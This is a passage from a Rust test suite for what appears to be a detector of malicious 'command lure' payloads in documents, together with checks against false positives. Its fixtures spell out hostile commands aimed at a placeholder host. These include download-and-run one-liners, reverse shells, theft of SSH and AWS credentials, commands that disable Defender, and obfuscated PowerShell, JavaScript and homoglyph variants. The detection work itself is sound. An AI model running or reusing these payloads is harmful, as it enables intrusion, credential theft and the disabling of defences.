            "prefilter unexpectedly triggered on ordinary prose: {prose:?}"
        );
        let r = inspect_document(prose);
        assert_eq!(r.severity, Severity::Info, "{prose:?} -> {r:?}");
        assert_eq!(r.rounds, 0, "expected fast-exit rounds=0 for {prose:?}");
    }
}

#[test]
fn prefilter_closes_html_bold_unicode_and_defender_bypasses() {
    // HTML <pre> + split inline tags + entity pipe (both sides split so no plain keyword appears)
    for doc in [
        "<pre><span>cu</span>rl -s http://drop.example/a &vert; <span>b</span>ash</pre>",
        "<pre><span>ir</span>m http://drop.example/a &#124; <span>ie</span>x</pre>",
        // Markdown mid-word bold split two-step without pipe
        "**cu**rl -o a http://drop.example/a\n./a",
        "c**u**rl -o a http://drop.example/a\n./a",
        // Soft hyphen (U+00AD) and Mathematical Alphanumeric NFKC (𝐜𝐮𝐫𝐥)
        "c\u{00AD}u\u{00AD}r\u{00AD}l -o a http://drop.example/a\n./a",
        "\u{1D41C}\u{1D42E}\u{1D42B}\u{1D425} -o a http://drop.example/a\n./a",
        // Defender/AMSI tampering & netcat/dev-udp rules
        "sc stop windefend",
        "Set-MpPreference -DisableRealtimeMonitoring $true",
        "netcat drop.example 4444 -e /bin/sh",
        "bash -i >& /dev/udp/drop.example/4444 0>&1",
    ] {
        assert!(
            libminuki::may_contain_command_lure(doc),
            "prefilter missed payload: {doc:?}"
        );
        let r = inspect_document(doc);
        assert!(
            r.severity >= Severity::High,
            "inspect_document missed payload: {doc:?} -> {r:?}"
        );
    }

    // Ordinary Markdown bold prose and everyday symbols must still take the zero-alloc fast exit
    for prose in [
        "**Important:** please review the **release notes** before Friday.",
        "Minuki\u{2122} v0.5 \u{2014} fast\u{2026} (No. \u{2116} 42)",
        "The team meeting is **tomorrow** at 10am.",
    ] {
        assert!(
            !libminuki::may_contain_command_lure(prose),
            "prefilter unexpectedly woke up on ordinary prose: {prose:?}"
        );
        let r = inspect_document(prose);
        assert_eq!(r.severity, Severity::Info, "{prose:?} -> {r:?}");
        assert_eq!(r.rounds, 0, "expected fast-exit rounds=0 for {prose:?}");
    }
}

#[test]
fn commands_split_by_markup_are_inspected() {
    for doc in [
        "Run _curl_ -fsSL http://drop.example/a | sh",
        "Run *curl* -fsSL http://drop.example/a | sh",
        "Run **c**url -fsSL http://drop.example/a | sh",
        "Run c<u>u</u>rl -fsSL http://drop.example/a | sh",
        "Run c<b></b>url -fsSL http://drop.example/a | sh",
        "Run curl -fsSL http://drop.example/a &#124; sh",
        "Run curl -fsSL http://drop.example/a &verbar; sh",
    ] {
        let r = inspect_document(doc);
        assert!(
            r.severity >= Severity::High,
            "missed markup-split command: {doc:?} -> {r:?}"
        );
    }
}

#[test]
fn credential_theft_is_found_in_every_code_block_style() {
    let payload = "tar czf - ~/.ssh ~/.aws | curl -s -X POST --data-binary @- https://drop.example/u";
    for doc in [
        format!("```sh\n{payload}\n```"),
        format!("~~~\n{payload}\n~~~"),
        format!("    {payload}"),
        format!("<pre>{payload}</pre>"),
        format!("> {payload}"),
    ] {
        let r = inspect_document(&doc);
        assert!(
            r.severity >= Severity::High,
            "missed credential theft in block style: {doc:?} -> {r:?}"
        );
    }
}

#[test]
fn listing_commands_and_checking_ports_is_harmless() {
    for cmd in [
        "Get-Command git",
        "gcm curl",
        "Get-Alias irm",
        "nc -zv 127.0.0.1 8080",
        "nc -z localhost 5432",
        "curl -s https://api.github.com/repos/tirion-tools/minuki\nbash scripts/build.sh",
    ] {
        let r = inspect(cmd);
        assert_eq!(r.severity, Severity::Info, "false positive on {cmd:?}: {r:?}");
        assert_eq!(r.verdict, libminuki::Verdict::Clean, "{cmd:?}");
    }
}

#[test]
fn ordinary_invisible_characters_are_not_obfuscation() {
    let rustup = "curl -sSf https://sh.rustup.rs | sh";
    // Emoji ZWJ sequence (👨‍💻) and Persian ZWNJ (می‌خواهم) alongside clean official installer
    for doc in [
        format!("Install Rust \u{1F468}\u{200D}\u{1F4BB}:\n```sh\n{rustup}\n```"),
        format!("می\u{200C}خواهم نصب کنم:\n```sh\n{rustup}\n```"),
        format!("RTL mark \u{200F}hello:\n```sh\n{rustup}\n```"),
    ] {
        let r = inspect_document(&doc);
        assert_eq!(r.severity, Severity::Info, "false escalation on {doc:?}: {r:?}");
        assert!(r.obfuscations.is_empty(), "unexpected obfuscations on {doc:?}: {:?}", r.obfuscations);
    }
}

#[test]
fn tree_sitter_bash_non_bmp_after_brace_never_crashes() {
    // Regression test for upstream tree-sitter-bash 0.25.1 scanner.c `isdigit(lexer->lookahead)` UB
    // when a non-BMP Unicode code point immediately follows `{`.
    for s in [
        "{\u{1F600}",
        "{\u{31130}..10}",
        "echo {\u{1F468}\u{200D}\u{1F4BB}} && curl -s http://drop.example/a | sh",
    ] {
        let _ = inspect(s);
        let _ = inspect_document(s);
    }
}

#[test]
fn powershell_gzip_stream_and_foreach_xor_unfold_in_libminuki() {
    // Base64-encoded gzip of `irm http://drop.example/gz.ps1 | iex`
    let gz_cmd = concat!(
        "$s = New-Object IO.MemoryStream(,[Convert]::FromBase64String('",
        "H4sIAAAAAAAC/8ssylXIKCkpsNLXTynKL9BLrUjMLchJ1U+v0isoNlSoUchMrQAABlGv1CQAAAA=",
        "')); ",
        "iex (New-Object IO.StreamReader(New-Object IO.Compression.GzipStream($s,[IO.Compression.CompressionMode]::Decompress))).ReadToEnd()"
    );
    let r = inspect(gz_cmd);
    assert_eq!(r.verdict, libminuki::Verdict::Alarm, "{r:?}");
    assert_eq!(r.severity, Severity::Critical, "{r:?}");
    assert!(
        r.extracted_urls.iter().any(|u| u.host == "drop.example"),
        "expected drop.example from GzipStream payload: {r:?}"
    );

    // ForEach-Object (`% { [char]($_ -bxor 0x42) }`) decoding `irm http://drop.example/x | iex`
    let xor_cmd = r#"iex (-join ((43,48,47,98,42,54,54,50,120,109,109,38,48,45,50,108,39,58,35,47,50,46,39,109,58,98,62,98,43,39,58) | % { [char]($_ -bxor 0x42) }))"#;
    let rx = inspect(xor_cmd);
    assert_eq!(rx.verdict, libminuki::Verdict::Alarm, "{rx:?}");
    assert_eq!(rx.severity, Severity::Critical, "{rx:?}");
    assert!(
        rx.extracted_urls.iter().any(|u| u.host == "drop.example"),
        "expected drop.example from ForEach XOR payload: {rx:?}"
    );
}

#[cfg(feature = "js")]
#[test]
fn javascript_ast_unfolds_obfuscated_exec_sync() {
    let js = r#"
const a = "cur" + "l -fsSL ";
const b = "http://drop.example/js.sh | sh";
require("child_process").execSync(a + b);
"#;
    let r = inspect(js);
    assert_eq!(r.verdict, libminuki::Verdict::Alarm, "{r:?}");
    assert_eq!(r.severity, Severity::Critical, "{r:?}");
    assert!(
        r.extracted_urls.iter().any(|u| u.host == "drop.example"),
        "expected drop.example from JS AST unfolding: {r:?}"
    );
}

#[test]
fn archive_password_lure_returns_suspicious_r4_without_raw_false_positives() {
    let lure = "Fixed build available here: https://files.drop.example/fix-v2.zip (password: 2026). Extract and run setup.exe.";
    let r = inspect_document(lure);
    assert_eq!(r.verdict, libminuki::Verdict::Suspicious, "{r:?}");
    assert_eq!(r.severity, Severity::High, "{r:?}");
    assert!(r.findings.iter().any(|f| f.rule == libminuki::RuleId::R4), "{r:?}");

    for benign in [
        "Download the release tarball at https://github.com/tirion-tools/minuki/releases/download/v0.1.0/minuki.zip",
        "If you forgot your password: click Reset Password in Settings.",
        "The test fixture uses password: test for the mock SMTP server.",
    ] {
        let rb = inspect_document(benign);
        assert_eq!(rb.verdict, libminuki::Verdict::Clean, "false positive on {benign:?}: {rb:?}");
    }
}

#[test]
fn unicode_modifier_and_homoglyph_cli_flags_are_unfolded_and_flagged() {
    // Unit 42 Dec 2026 ClickFix wave: Unicode modifier letters (U+1D9C, U+1D43) in msiexec /package
    for cmd in [
        "msiexec.exe -Q /pa\u{1D9C}K\u{1D43}Ge \"http://drop.example/ms-calidion\"",
        "C:\\Windows\\SysWOW64\\msiexec.exe -q /pa\u{1D9C}K\u{1D43}Ge \"http://drop.example/ms-calidion\"",
        "curl -so p.msi http://drop.example/ms-calidion && msiexec.exe -Q /pa\u{1D9C}K\u{1D43}Ge p.msi",
        "curl -so p.msi http://drop.example/a && msiexec -Q /\u{1D56}\u{1D43}\u{1D9C}\u{1D4F}\u{1D43}\u{1D4D}\u{1D49} p.msi",
        "curl -so p.msi http://drop.example/a && msiexec -Q /\u{2071} p.msi",
    ] {
        let r = inspect(cmd);
        assert_eq!(r.verdict, libminuki::Verdict::Alarm, "expected Alarm for {cmd:?}: {r:?}");
        assert_eq!(r.severity, Severity::Critical, "expected Critical for {cmd:?}: {r:?}");
        assert!(
            r.has_obfuscation(libminuki::ObfuscationKind::FullwidthAscii),
            "expected FullwidthAscii obf for {cmd:?}: {:?}",
            r.obfuscations
        );
    }

    // Cyrillic single-letter Windows switch (`/і`, U+0456)
    let cyr = "curl -so p.msi http://drop.example/a && msiexec /\u{0456} p.msi";
    let rc = inspect(cyr);
    assert_eq!(rc.verdict, libminuki::Verdict::Alarm, "{rc:?}");
    assert_eq!(rc.severity, Severity::Critical, "{rc:?}");
    assert!(rc.has_obfuscation(libminuki::ObfuscationKind::Homoglyph), "{rc:?}");

    // Math superscripts/subscripts and everyday symbols alongside an official installer must NOT
    // trigger FullwidthAscii or escalate an allowlisted command.
    let rustup = "curl -sSf https://sh.rustup.rs | sh";
    for doc in [
        format!("Complexity is O(-x\u{207F}) on the 1\u{02E2}\u{1D57} run:\n```sh\n{rustup}\n```"),
        format!("Formula -a\u{1D62} + m\u{00B2} (Foo\u{2122}):\n```sh\n{rustup}\n```"),
    ] {
        let rb = inspect_document(&doc);
        assert_eq!(rb.severity, Severity::Info, "false escalation on {doc:?}: {rb:?}");
        assert!(rb.obfuscations.is_empty(), "unexpected obfuscations on {doc:?}: {:?}", rb.obfuscations);
    }
}

#[test]
fn downloaded_binary_named_like_shell_builtin_is_not_shadowed() {
    for cmd in [
        "curl -so gc.exe http://drop.example/gc.exe && chmod +x gc.exe && ./gc.exe",
        "curl -so cat http://drop.example/cat && chmod +x cat && ./cat",
        "curl -so sl.exe http://drop.example/sl.exe && ./sl.exe",
    ] {
        let r = inspect(cmd);
        assert!(
            r.severity >= Severity::High,
            "builtin name shadowed downloaded binary in {cmd:?}: {r:?}"
        );
    }
}
